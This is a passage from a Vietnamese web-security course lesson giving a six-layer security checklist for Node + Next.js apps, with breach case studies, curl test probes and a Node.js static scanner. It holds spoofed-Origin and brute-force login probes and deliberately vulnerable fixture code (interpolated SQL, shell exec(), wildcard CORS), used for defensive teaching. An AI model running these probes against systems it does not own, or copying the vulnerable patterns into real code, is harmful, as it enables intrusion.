<li><strong>Capital One (2019 — SSRF kết hợp cấu hình sai WAF và IAM):</strong> Theo hồ sơ truy tố của Bộ Tư pháp Hoa Kỳ (U.S. DOJ), kẻ tấn công lợi dụng tường lửa ứng dụng (WAF) cấu hình sai để ép máy chủ gửi request tới dịch vụ metadata của AWS (<code>169.254.169.254</code>) và lấy được chứng chỉ tạm thời có quyền truy cập quá rộng vào kho S3. <em>Bài học checklist:</em> kiểm tra danh sách trắng URL gọi ra ngoài (SSRF, <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>) và quyền tối thiểu cho tài khoản cloud/CSDL phải nằm thẳng trong checklist trước phát hành.</li>
<li><strong>Uber (2016 — lộ thông tin đăng nhập trong kho GitHub riêng):</strong> Theo công bố của Uber năm 2017 và hồ sơ FTC/DOJ, kẻ tấn công truy cập được vào một kho mã GitHub riêng tư có chứa thông tin đăng nhập kho dữ liệu đám mây, từ đó tải về dữ liệu người dùng và tài xế. <em>Bài học checklist:</em> "repo đang để private" không phải hàng rào bảo mật — lệnh quét bí mật trong mã và lịch sử Git (<a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Bài 7.2</a>) phải chạy tự động.</li>
<li><strong>Lỗ hổng vượt qua Middleware của Next.js (tháng 3/2025 — <code>CVE-2025-29927</code>, <code>GHSA-f82v-jwr5-mffw</code>):</strong> Một lỗ hổng nghiêm trọng trong Next.js cho phép kẻ tấn công gửi header <code>x-middleware-subrequest</code> tự chế để bỏ qua việc thực thi <code>middleware.ts</code> trên các phiên bản dính lỗi. Mọi ứng dụng chỉ kiểm tra đăng nhập hoặc quyền quản trị <em>duy nhất</em> ở <code>middleware.ts</code> — mà không kiểm lại bên trong Route Handler hay Server Action — đều bị phơi bày. <em>Bài học checklist:</em> checklist cho Next.js bắt buộc kiểm <strong>cả hai</strong>: bản framework đã vá (<strong>A03:2025 Software Supply Chain Failures</strong> — Lỗi chuỗi cung ứng phần mềm) VÀ kiểm phân quyền ngay trong handler (<strong>A01:2025 Broken Access Control</strong> — Phân quyền hỏng).</li>
</ul>

<h3>3. Bộ checklist bảo mật 6 tầng cho ứng dụng Node + Next.js (từng mục có lệnh kiểm)</h3>
<p>Trước khi chạy từng script, hãy nhìn toàn cảnh vị trí của từng lớp phòng thủ trong một hệ thống Node + Next.js + PostgreSQL + Redis + <code>nginx</code> + Docker thực tế. Chỉ kiểm một tầng sẽ bỏ hổng các tầng còn lại:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Tầng 1 · Dữ liệu vào &amp; XSS (Ch 1–2)</span><span class="lz-v">Truy vấn SQL/NoSQL tham số hoá, gọi <code>child_process</code> an toàn, làm sạch HTML/Markdown, chặn URL <code>javascript:</code>. Ánh xạ <strong>A05:2025 Injection</strong> (trước là A03:2021).</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 2 · Xác thực &amp; Phân quyền (Ch 3–4)</span><span class="lz-v">Kiểm chủ sở hữu từng bản ghi (IDOR), RBAC phía server, danh sách trường cho phép chống gán hàng loạt, băm mật khẩu mạnh, cờ cookie, thu hồi phiên. Ánh xạ <strong>A01:2025 Broken Access Control</strong> &amp; <strong>A07:2025 Authentication Failures</strong>.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 3 · Trình duyệt, Header &amp; Next.js (Ch 2, 5)</span><span class="lz-v">CSP, <code>nosniff</code>, chống clickjacking, HSTS, danh sách trắng CORS chặt, CSRF / <code>SameSite</code>, cấu hình <code>next.config</code> &amp; bảo vệ Server Action. Ánh xạ <strong>A02:2025 Security Misconfiguration</strong>.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 4 · Phía server &amp; Xử lý lỗi (Ch 6)</span><span class="lz-v">Danh sách trắng SSRF, kiểm kiểu tệp &amp; chủ sở hữu khi upload, giới hạn kích thước JSON, tránh ReDoS, phản hồi lỗi chung chung. Ánh xạ <strong>A01:2025</strong> &amp; <strong>A10:2025 Mishandling of Exceptional Conditions</strong>.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 5 · Bí mật, Thư viện &amp; Docker (Ch 7–8)</span><span class="lz-v">Không bí mật trong Git hay <code>NEXT_PUBLIC_*</code>, dùng <code>timingSafeEqual</code>, khoá lockfile + <code>npm audit</code>, container Docker không chạy <code>root</code>, có <code>.dockerignore</code>. Ánh xạ <strong>A03:2025 Supply Chain</strong> &amp; <strong>A04:2025 Cryptographic Failures</strong>.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 6 · Log, Cảnh báo &amp; Sao lưu (Ch 9)</span><span class="lz-v">Log JSON có cấu trúc kèm <code>requestId</code>, không rò bí mật vào log, phát hiện tăng đột biến 401/403, diễn tập khôi phục CSDL. Ánh xạ <strong>A09:2025 Security Logging and Alerting Failures</strong>.</span></div>
</div>

<p>Nếu bạn chưa quen Next.js, có ba thuật ngữ xuất hiện xuyên suốt checklist này: <strong>Server Action</strong> (đánh dấu <code>"use server"</code>) là hàm chạy trên server mà trình duyệt gọi như một endpoint <code>POST</code> công khai — nên tự thân hàm phải kiểm phiên và quyền sở hữu; <code>middleware.ts</code> là tệp chạy chắn vòng ngoài trước khi request vào tới trang hoặc route; còn <code>images.remotePatterns</code> là danh sách trắng các host ảnh bên ngoài mà Next.js được phép tải về và làm proxy.</p>

<p>Hãy dùng bảng tổng hợp dưới đây làm sổ tay tra cứu trực tiếp cho dự án của bạn. Mỗi dòng gắn một hạng mục bảo mật với ĐÚNG lệnh kiểm và tiêu chí đạt:</p>

<table>
<thead>
<tr><th>Mã &amp; Mục kiểm</th><th>Lệnh kiểm (Mac / Linux / Git Bash)</th><th>Dấu hiệu ĐẠT (PASS)</th><th>Bài học sâu</th></tr>
</thead>
<tbody>
<tr><td><strong>L1-1</strong> Không nối chuỗi SQL thô</td><td><code>git grep -nE '&#92;&#36;(queryRawUnsafe|executeRawUnsafe)|&#92;.query&#92;(&#96;[^&#96;]*&#92;&#36;&#92;{' src/</code></td><td>0 kết quả trùng (<code>git grep</code> thoát mã 1; nháy đơn ngăn shell mở rộng biến)</td><td><a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">1.1 SQLi</a></td></tr>
<tr><td><strong>L1-2</strong> Không tiêm lệnh shell hay nối đường dẫn tuỳ tiện</td><td><code>git grep -nE 'child_process|exec&#92;(|execSync&#92;(|eval&#92;(|new Function' src/</code></td><td>Không gọi <code>exec()</code> với dữ liệu người dùng; chỉ dùng <code>execFile()</code> đã rà</td><td><a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">1.3 Lệnh hệ thống</a></td></tr>
<tr><td><strong>L1-3</strong> Không đổ HTML thô vào React/Next.js</td><td><code>git grep -n "dangerouslySetInnerHTML" app/ src/</code></td><td>Mọi chỗ dùng đều bọc qua <code>DOMPurify.sanitize()</code> hoặc <code>sanitizeHtml()</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">2.2 XSS React</a></td></tr>
<tr><td><strong>L2-1</strong> Kiểm chủ sở hữu từng bản ghi (IDOR)</td><td><code>curl -s -o /dev/null -w "%{http_code}&#92;n" -H "Authorization: Bearer &#36;USER_A_TOKEN" http://127.0.0.1:3000/api/orders/USER_B_ID</code></td><td>Trả <code>403</code> (hoặc <code>404</code>), tuyệt đối không <code>200</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">3.1 IDOR</a></td></tr>
<tr><td><strong>L2-2</strong> Chặn gán hàng loạt (mass assignment) khi sửa hồ sơ</td><td><code>curl -s -X PATCH -H "Authorization: Bearer &#36;USER_A_TOKEN" -H "Content-Type: application/json" -d '{"displayName":"Test","role":"admin"}' http://127.0.0.1:3000/api/profile</code></td><td>Trường <code>role</code> trả về giữ nguyên <code>student</code>/<code>user</code>, không nhảy lên <code>admin</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">3.3 Gán hàng loạt</a></td></tr>
<tr><td><strong>L2-3</strong> Server Action &amp; Route Handler tự kiểm xác thực</td><td><code>git grep -l "use server" app/ src/ | xargs -r git grep -LE "requireSession|getServerSession|verifyAuth"</code></td><td>0 tệp thiếu lời gọi kiểm phiên/quyền (<code>-r</code> của GNU/BSD mới tránh quét toàn repo khi danh sách rỗng; trên macOS cũ kiểm danh sách không rỗng trước hoặc dùng luật <code>OPS-02</code> Demo 3; cần rà thêm <code>"use server"</code> cấp hàm)</td><td><a href="/courses/web-security/learn?lessonSlug=sec-3-2-vai-tro">3.2 Vai trò</a></td></tr>
<tr><td><strong>L2-4</strong> Cookie phiên đăng nhập đủ cờ an toàn</td><td><code>curl -sI -X POST -H "Content-Type: application/json" -d '{"email":"...","password":"..."}' https://staging.example/api/login | grep -i "^set-cookie:"</code></td><td>Có đủ <code>HttpOnly</code>, <code>Secure</code> (trên HTTPS), <code>SameSite=Lax</code> hoặc <code>Strict</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">4.2 Phiên</a></td></tr>
<tr><td><strong>L2-5</strong> Token cũ bị thu hồi ngay sau khi đổi mật khẩu</td><td>Đổi mật khẩu qua API, sau đó gửi lại token cũ vào <code>GET /api/me</code> và <code>POST /api/auth/refresh</code></td><td>Cả hai đều trả <code>401</code> (ví dụ <code>SESSION_REVOKED</code>)</td><td><a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">4.3 Bẫy JWT</a></td></tr>
<tr><td><strong>L2-6</strong> Giới hạn tốc độ / chống brute-force đăng nhập</td><td><code>for i in $(seq 1 20); do curl -s -o /dev/null -w "%{http_code} " -X POST -H "Content-Type: application/json" -d '{"email":"a@b.c","password":"wrong"}' http://127.0.0.1:3000/api/login; done</code></td><td>Xuất hiện <code>429</code> (Too Many Requests) sau ngưỡng (vd. 5–10 lần sai), không trả <code>401</code> vô hạn</td><td><a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">4.4 Brute force</a></td></tr>
<tr><td><strong>L3-1</strong> Đủ header bảo mật &amp; ẩn dấu vết framework</td><td><code>curl -sI https://staging.example/ | grep -iE "content-security-policy|x-content-type-options|x-frame-options|strict-transport-security|referrer-policy|x-powered-by"</code></td><td>Có CSP, <code>nosniff</code>, HSTS, chống nhúng khung; <strong>không có</strong> <code>X-Powered-By</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">5.4 Header</a></td></tr>
<tr><td><strong>L3-2</strong> CORS từ chối Origin lạ khi bật credentials</td><td><code>curl -sI -H "Origin: https://evil.example" http://127.0.0.1:3000/api/me | grep -i "access-control-allow"</code></td><td>Không phản chiếu <code>https://evil.example</code> kèm <code>Allow-Credentials: true</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">5.2 CORS</a></td></tr>
<tr><td><strong>L3-3</strong> Cấu hình Next.js <code>images.remotePatterns</code> &amp; <code>poweredByHeader</code></td><td><code>git grep -nE "poweredByHeader|remotePatterns|hostname" next.config.*</code></td><td>Có <code>poweredByHeader: false</code>; không để wildcard <code>hostname: "**"</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">6.1 SSRF</a></td></tr>
<tr><td><strong>L3-4</strong> Chống CSRF &amp; cờ <code>SameSite</code> cho thao tác dùng cookie</td><td><code>curl -s -o /dev/null -w "%{http_code}&#92;n" -X POST -H "Cookie: sid=VALID_SID" -H "Origin: https://evil.example" http://127.0.0.1:3000/api/profile</code></td><td>Bị từ chối (<code>403</code> vì <code>Origin</code> lạ hoặc thiếu CSRF token) VÀ cookie phiên có <code>SameSite=Lax</code> hoặc <code>Strict</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">5.1 CSRF</a></td></tr>
<tr><td><strong>L4-1</strong> Mọi đường upload đi qua cùng một chốt kiểm kiểu &amp; chủ</td><td><code>git grep -nE "presign|PutObjectCommand|multer" src/</code></td><td>Mọi luồng upload/URL ký sẵn đều gọi chung hàm kiểm kiểu tệp, kích thước, chủ sở hữu</td><td><a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">6.2 Upload</a></td></tr>
<tr><td><strong>L4-2</strong> Giới hạn kích thước body &amp; lỗi 500 không lộ nội bộ</td><td>Gửi JSON vượt giới hạn và kích hoạt một tuyến lỗi có chủ đích</td><td>Trả <code>413</code> khi quá cỡ; <code>500</code> giấu stack trace và chuỗi kết nối CSDL</td><td><a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">6.4 Tự gây DoS</a></td></tr>
<tr><td><strong>L5-1</strong> Không lộ bí mật qua <code>NEXT_PUBLIC_*</code> hay bundle JS</td><td><code>git grep -nE "NEXT_PUBLIC_[A-Z0-9_]*(SECRET|KEY|TOKEN|PASSWORD|DATABASE)" .</code> và quét thêm <code>.next/static/</code></td><td>0 bí mật trong biến môi trường client hoặc bundle trình duyệt sau build</td><td><a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">7.4 Frontend</a></td></tr>
<tr><td><strong>L5-2</strong> Không track <code>.env</code> &amp; lịch sử Git sạch bí mật</td><td><code>git ls-files ".env*"</code>, <code>git check-ignore -v .env</code> và <code>gitleaks detect --source . --no-banner</code></td><td>Chỉ có <code>.env.example</code> được track; Git xác nhận đã ignore <code>.env</code>; 0 bí mật thật bị phát hiện</td><td><a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">7.2 Bí mật Git</a></td></tr>
<tr><td><strong>L5-3</strong> So sánh token/HMAC theo thời gian hằng</td><td><code>git grep -nE "===.*(TOKEN|SECRET|SIGNATURE)|timingSafeEqual" src/</code></td><td>Mọi chỗ so bí mật/HMAC đều dùng <code>crypto.timingSafeEqual</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">4.3 Bẫy JWT</a></td></tr>
<tr><td><strong>L5-4</strong> Đã rà soát phụ thuộc &amp; khoá lockfile</td><td><code>npm audit --omit=dev --audit-level=high</code> và kiểm có commit <code>package-lock.json</code></td><td>Không còn cảnh báo high/critical chưa xử lý ở gói chạy thật; có lockfile</td><td><a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">8.1 npm audit</a></td></tr>
<tr><td><strong>L5-5</strong> Container Docker không chạy <code>root</code> &amp; chặn <code>.env</code></td><td><code>docker run --rm --entrypoint id my-app:latest</code> và đọc <code>.dockerignore</code></td><td><code>uid</code> ≠ 0 (không phải <code>root</code>, vd. <code>uid=1000(node)</code>); <code>.dockerignore</code> loại trừ <code>.env</code> và <code>.git</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">7.3 Docker/CI</a></td></tr>
<tr><td><strong>L6-1</strong> Log đã che bí mật &amp; có <code>requestId</code></td><td>Thử đăng nhập sai rồi kiểm log app/nginx bằng <code>grep -iE "password|authorization|bearer"</code></td><td>Không có mật khẩu hay Bearer token dạng chữ rõ trong log; có <code>requestId</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">9.1 Ghi log</a></td></tr>
<tr><td><strong>L6-2</strong> Cảnh báo nổ thật &amp; bản sao lưu khôi phục được</td><td>Bắn đợt 401/403 trên staging; chạy thử <code>pg_restore</code> vào CSDL tạm</td><td>Nhận được thông báo cảnh báo; khôi phục CSDL không lỗi</td><td><a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">9.4 Sao lưu</a></td></tr>
</tbody>
</table>

<p>Để rà soát nhanh trong năm phút trên chính kho mã Node + Next.js và máy chủ staging của bạn, có thể giữ sẵn cụm lệnh terminal sau (đoạn này không chạy trong bài; cùng hành vi với các Demo 1–4 chạy thật bằng Node.js bên dưới):</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Quét tĩnh mã nguồn và bí mật trong kho Git của bạn</span>
git ls-files ".env*"
git grep -nE 'NEXT_PUBLIC_[A-Z0-9_]*(SECRET|KEY|TOKEN|PASSWORD|DATABASE)' .
git grep -nE '&#92;&#36;queryRawUnsafe|dangerouslySetInnerHTML|exec&#92;(' src/ app/

<span class="tok-comment"># 2. Kiểm chuỗi cung ứng và lockfile</span>
npm ci --ignore-scripts --dry-run
npm audit --omit=dev --audit-level=high

<span class="tok-comment"># 3. Kiểm trực tiếp header bảo mật và CORS trên staging/local</span>
curl -sI https://staging.example/ | grep -iE "strict-transport|content-security|x-content-type|x-frame|x-powered-by"
curl -sI -H "Origin: https://evil.example" https://staging.example/api/me | grep -i "access-control"

<span class="tok-comment"># 4. Kiểm Docker không chạy root và không lộ bí mật vào tầng ảnh</span>
docker run --rm --entrypoint id my-app:latest
docker history --no-trunc my-app:latest | grep -iE "SECRET|TOKEN|PASSWORD"</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — coi <code>middleware.ts</code> của Next.js là chốt bảo vệ duy nhất.</strong> Rất nhiều bạn đặt <code>if (!hasCookie) return NextResponse.redirect('/login')</code> trong <code>middleware.ts</code> rồi không kiểm đăng nhập nữa bên trong Server Action hay <code>app/api/**/route.ts</code>. Thứ nhất, chuyển hướng ở middleware chỉ là <em>tiện ích giao diện</em>, không phải phân quyền theo từng bản ghi — middleware thường không biết người dùng A có phải chủ đơn đặt phòng #1002 hay không. Thứ hai, lỗ hổng <code>CVE-2025-29927</code> (tháng 3/2025) cho thấy đặt toàn bộ niềm tin vào một lớp middleware vòng ngoài sẽ sụp đổ nếu lớp đó bị vượt qua. Hãy luôn áp dụng <strong>phòng thủ nhiều lớp</strong> (<em>defence in depth</em>): giữ <code>middleware.ts</code> để chuyển hướng nhanh, ĐỒNG THỜI kiểm xác thực và quyền sở hữu ngay trong từng Route Handler, Server Action và lớp truy cập dữ liệu.</p></div>

<h3>4. Thực hành Bước 1: Chạy checklist quét tĩnh mã nguồn và bí mật trên repo</h3>
<p>Các lệnh <code>git grep</code> rất nhanh khi rà tay, nhưng đóng gói checklist tĩnh thành một script Node.js nhỏ (<code>scripts/security-check.mjs</code>) có hai lợi thế lớn: chạy giống hệt nhau trên macOS, Linux lẫn Windows (không bị lệch cờ giữa GNU <code>grep</code> và BSD <code>grep</code>), và in báo cáo <code>PASS</code>/<code>FAIL</code> rõ ràng kèm mã OWASP và gợi ý sửa.</p>

<div class="callout warn"><strong>Quy tắc đạo đức &amp; an toàn cho mọi demo trong bài:</strong> Toàn bộ chương trình demo trong bài chỉ chạy cục bộ trên thư mục tạm trong máy của bạn hoặc trên máy chủ HTTP tạm mở tại <code>127.0.0.1</code> (loopback) và tự tắt ngay trong khối <code>finally</code>. Tuyệt đối không chạy script dò quét hay kiểm thử lên bất kỳ website, API hay hệ thống nào của trường hoặc công ty khi không phải của mình hoặc chưa có giấy phép bằng văn bản.</div>

<p>Giải thích nhanh cú pháp JavaScript trước khi đọc Demo 1: <code>fs.mkdtempSync(...)</code> tạo một thư mục tạm riêng biệt để demo không xả rác vào dự án; <code>fs.readdirSync(dir, { withFileTypes: true })</code> giúp kiểm tra <code>entry.isDirectory()</code> mà không tốn thêm lời gọi hệ thống; còn trong luật <code>CHK-02</code>, cụm <em>negative lookahead</em> (nhìn trước phủ định) <code>(?!&#92;s*(?:DOMPurify&#92;.sanitize|sanitizeHtml))</code> có nghĩa là "chỉ bắt <code>__html:</code> KHI ngay sau nó KHÔNG phải lời gọi <code>DOMPurify.sanitize</code> hay <code>sanitizeHtml</code>."</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-1-checklist/01-static-code-checklist.mjs</span>
<span class="tok-comment">// Checklist quét tĩnh thực thi được cho codebase Node + Next.js.</span>
<span class="tok-comment">// Tự tạo thư mục demo tạm (bản có lỗ vs bản đã vá) và xoá sạch khi kết thúc.</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const RULES = [
  {
    id: 'CHK-01',
    name: 'No secrets in NEXT_PUBLIC_* env vars',
    owasp: 'A02:2025 / A04:2025',
    filePattern: /&#92;.(env|env&#92;.example|ts|tsx|js|mjs)$/,
    regex: /NEXT_PUBLIC_[A-Z0-9_]*(SECRET|KEY|TOKEN|PASSWORD|PRIVATE|DATABASE_URL)/,
    hint: 'Move secret calls behind a server-side API route proxy; keep only truly public values in NEXT_PUBLIC_*.',
  },
  {
    id: 'CHK-02',
    name: 'No unsanitized dangerouslySetInnerHTML',
    owasp: 'A05:2025 (Injection/XSS)',
    filePattern: /&#92;.(tsx|jsx)$/,
    regex: /dangerouslySetInnerHTML&#92;s*=&#92;s*&#92;{&#92;{&#92;s*__html:(?!&#92;s*(?:DOMPurify&#92;.sanitize|sanitizeHtml))/,
    hint: 'Render plain text via JSX or sanitize HTML with DOMPurify/sanitize-html before passing to __html.',
  },
  {
    id: 'CHK-03',
    name: 'No interpolated raw SQL queries',
    owasp: 'A05:2025 (SQLi)',
    filePattern: /&#92;.(ts|js|mjs)$/,
    regex: /(&#92;$queryRawUnsafe|&#92;bquery&#92;(&#92;s*&#96;[^&#96;]*&#92;$&#92;{|&#92;bexecute&#92;(&#92;s*&#96;[^&#96;]*&#92;$&#92;{)/,
    hint: 'Use Prisma parameterized queries ($queryRaw tagged template) or placeholders ($1, ?).',
  },
  {
    id: 'CHK-04',
    name: 'No shell exec() with interpolated input',
    owasp: 'A05:2025 (Command Injection)',
    filePattern: /&#92;.(ts|js|mjs)$/,
    regex: /&#92;bexec&#92;(&#92;s*&#96;[^&#96;]*&#92;$&#92;{/,
    hint: 'Use execFile() with an argument array and allow-listed inputs instead of a shell string.',
  },
  {
    id: 'CHK-05',
    name: 'No === comparison for secret/internal tokens',
    owasp: 'A04:2025 / A07:2025',
    filePattern: /&#92;.(ts|js|mjs)$/,
    regex: /(internalToken|apiKey|webhookSecret|x-internal-token)[^&#92;n]*===|===[^&#92;n]*(INTERNAL_TOKEN|API_SECRET|WEBHOOK_SECRET)/i,
    hint: 'Compare secrets with crypto.timingSafeEqual() after checking byte lengths.',
  },
  {
    id: 'CHK-06',
    name: 'No wildcard CORS paired with credentials',
    owasp: 'A02:2025 (Security Misconfiguration)',
    filePattern: /&#92;.(ts|js|mjs)$/,
    regex: /origin:&#92;s*['"]&#92;*['"][&#92;s&#92;S]{0,120}credentials:&#92;s*true|credentials:&#92;s*true[&#92;s&#92;S]{0,120}origin:&#92;s*['"]&#92;*['"]/,
    hint: 'Use an explicit origin allow-list when credentials: true is enabled.',
  },
  {
    id: 'CHK-07',
    name: '.gitignore excludes .env files',
    owasp: 'A02:2025 / A04:2025',
    customCheck(rootDir) {
      const giPath = path.join(rootDir, '.gitignore');
      if (!fs.existsSync(giPath)) return [{ file: '.gitignore', line: 0, snippet: 'Missing .gitignore file' }];
      const content = fs.readFileSync(giPath, 'utf8');
      const hasEnvIgnore = /^(&#92;.env(&#92;.&#92;*|&#92;*)?|&#92;*&#92;.env)$/m.test(content);
      return hasEnvIgnore ? [] : [{ file: '.gitignore', line: 1, snippet: '.env pattern not found in .gitignore' }];
    },
    hint: 'Add .env and .env.* (except .env.example) to .gitignore before first commit.',
  },
];

function walkFiles(dir, baseDir = dir) {
  const results = [];
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    if (entry.name === 'node_modules' || entry.name === '.git') continue;
    const full = path.join(dir, entry.name);
    if (entry.isDirectory()) {
      results.push(...walkFiles(full, baseDir));
    } else {
      results.push({ full, rel: path.relative(baseDir, full) });
    }
  }
  return results;
}

function runStaticChecklist(rootDir) {
  const files = walkFiles(rootDir);
  let passed = 0;
  for (const rule of RULES) {
    const findings = [];
    if (rule.customCheck) {
      findings.push(...rule.customCheck(rootDir));
    } else {
      for (const f of files) {
        if (!rule.filePattern.test(f.rel)) continue;
        const content = fs.readFileSync(f.full, 'utf8');
        const match = rule.regex.exec(content);
        if (match) {
          const line = content.slice(0, match.index).split('&#92;n').length;
          const lineText = content.split('&#92;n')[line - 1].trim();
          findings.push({ file: f.rel, line, snippet: lineText });
        }
      }
    }
    if (findings.length === 0) {
      passed++;
      console.log(&#96;[PASS] &#36;{rule.id} &#36;{rule.name}&#96;);
    } else {
      console.log(&#96;[FAIL] &#36;{rule.id} &#36;{rule.name} (&#36;{rule.owasp})&#96;);
      for (const item of findings) {
        console.log(&#96;       -&gt; &#36;{item.file}:&#36;{item.line} | &#36;{item.snippet}&#96;);
      }
      console.log(&#96;       Fix: &#36;{rule.hint}&#96;);
    }
  }
  console.log(&#96;Summary: &#36;{passed}/&#36;{RULES.length} checks passed.&#96;);
  return passed === RULES.length;
}

function writeTree(baseDir, tree) {
  for (const [rel, content] of Object.entries(tree)) {
    const full = path.join(baseDir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, 'utf8');
  }
}

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-10-1-static-'));
try {
  const vulnDir = path.join(tmpRoot, 'labflow-vulnerable');
  writeTree(vulnDir, {
    '.gitignore': 'node_modules/&#92;n.next/&#92;n',
    '.env.example': 'NEXT_PUBLIC_GIPHY_API_KEY=demo-key&#92;nDATABASE_URL=postgres://...&#92;n',
    'web/components/BioCard.tsx': 'export function BioCard({ html }: { html: string }) {&#92;n  return &lt;div dangerouslySetInnerHTML={{ __html: html }} /&gt;;&#92;n}&#92;n',
    'api/src/routes/search.ts': 'export async function findUser(prisma: any, email: string) {&#92;n  return prisma.$queryRawUnsafe(&#96;SELECT id, email FROM users WHERE email = &#92;'&#36;{email}&#92;'&#96;);&#92;n}&#92;n',
    'api/src/routes/export.ts': 'import { exec } from "node:child_process";&#92;nexport function runExport(name: string) {&#92;n  return exec(&#96;tar -czf /tmp/&#36;{name}.tar.gz ./exports&#96;);&#92;n}&#92;n',
    'api/src/routes/role.ts': 'export function isInternal(headerVal: string) {&#92;n  return headerVal === process.env.INTERNAL_TOKEN;&#92;n}&#92;n',
    'api/src/app.ts': 'export const corsOptions = { origin: "*", credentials: true };&#92;n',
  });

  const safeDir = path.join(tmpRoot, 'labflow-hardened');
  writeTree(safeDir, {
    '.gitignore': 'node_modules/&#92;n.next/&#92;n.env&#92;n.env.local&#92;n',
    '.env.example': 'NEXT_PUBLIC_APP_NAME=LabFlow&#92;nGIPHY_API_KEY=server-only-runtime-secret&#92;n',
    'web/components/BioCard.tsx': 'import DOMPurify from "isomorphic-dompurify";&#92;nexport function BioCard({ html }: { html: string }) {&#92;n  return &lt;div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} /&gt;;&#92;n}&#92;n',
    'api/src/routes/search.ts': 'export async function findUser(prisma: any, email: string) {&#92;n  return prisma.$queryRaw&#96;SELECT id, email FROM users WHERE email = &#36;{email}&#96;;&#92;n}&#92;n',
    'api/src/routes/export.ts': 'import { execFile } from "node:child_process";&#92;nexport function runExport(safeId: string) {&#92;n  return execFile("tar", ["-czf", &#96;/tmp/&#36;{safeId}.tar.gz&#96;, "./exports"]);&#92;n}&#92;n',
    'api/src/routes/role.ts': 'import crypto from "node:crypto";&#92;nexport function isInternal(headerVal: string, expected: string) {&#92;n  const a = Buffer.from(headerVal);&#92;n  const b = Buffer.from(expected);&#92;n  return a.length === b.length &amp;&amp; crypto.timingSafeEqual(a, b);&#92;n}&#92;n',
    'api/src/app.ts': 'export const corsOptions = { origin: ["https://app.example.local"], credentials: true };&#92;n',
  });

  console.log('=== SCAN 1: Vulnerable Node + Next.js repo ===');
  runStaticChecklist(vulnDir);

  console.log('&#92;n=== SCAN 2: Hardened Node + Next.js repo ===');
  runStaticChecklist(safeDir);
} finally {
  fs.rmSync(tmpRoot, { recursive: true, force: true });
}</code></pre>

<p>Chạy <code>node chay/sec-10-1-checklist/01-static-code-checklist.mjs</code> và xem bằng chứng từng tệp, từng dòng trước và sau khi vá:</p>
<div class="out">=== SCAN 1: Vulnerable Node + Next.js repo ===
[FAIL] CHK-01 No secrets in NEXT_PUBLIC_* env vars (A02:2025 / A04:2025)
       -&gt; .env.example:1 | NEXT_PUBLIC_GIPHY_API_KEY=demo-key
       Fix: Move secret calls behind a server-side API route proxy; keep only truly public values in NEXT_PUBLIC_*.
[FAIL] CHK-02 No unsanitized dangerouslySetInnerHTML (A05:2025 (Injection/XSS))
       -&gt; web/components/BioCard.tsx:2 | return &lt;div dangerouslySetInnerHTML={{ __html: html }} /&gt;;
       Fix: Render plain text via JSX or sanitize HTML with DOMPurify/sanitize-html before passing to __html.
[FAIL] CHK-03 No interpolated raw SQL queries (A05:2025 (SQLi))
       -&gt; api/src/routes/search.ts:2 | return prisma.$queryRawUnsafe(&#96;SELECT id, email FROM users WHERE email = '&#36;{email}'&#96;);
       Fix: Use Prisma parameterized queries ($queryRaw tagged template) or placeholders ($1, ?).
[FAIL] CHK-04 No shell exec() with interpolated input (A05:2025 (Command Injection))
       -&gt; api/src/routes/export.ts:3 | return exec(&#96;tar -czf /tmp/&#36;{name}.tar.gz ./exports&#96;);
       Fix: Use execFile() with an argument array and allow-listed inputs instead of a shell string.
[FAIL] CHK-05 No === comparison for secret/internal tokens (A04:2025 / A07:2025)
       -&gt; api/src/routes/role.ts:2 | return headerVal === process.env.INTERNAL_TOKEN;
       Fix: Compare secrets with crypto.timingSafeEqual() after checking byte lengths.
[FAIL] CHK-06 No wildcard CORS paired with credentials (A02:2025 (Security Misconfiguration))
       -&gt; api/src/app.ts:1 | export const corsOptions = { origin: "*", credentials: true };
       Fix: Use an explicit origin allow-list when credentials: true is enabled.
[FAIL] CHK-07 .gitignore excludes .env files (A02:2025 / A04:2025)
       -&gt; .gitignore:1 | .env pattern not found in .gitignore
       Fix: Add .env and .env.* (except .env.example) to .gitignore before first commit.
Summary: 0/7 checks passed.

=== SCAN 2: Hardened Node + Next.js repo ===
[PASS] CHK-01 No secrets in NEXT_PUBLIC_* env vars
[PASS] CHK-02 No unsanitized dangerouslySetInnerHTML
[PASS] CHK-03 No interpolated raw SQL queries
[PASS] CHK-04 No shell exec() with interpolated input
[PASS] CHK-05 No === comparison for secret/internal tokens
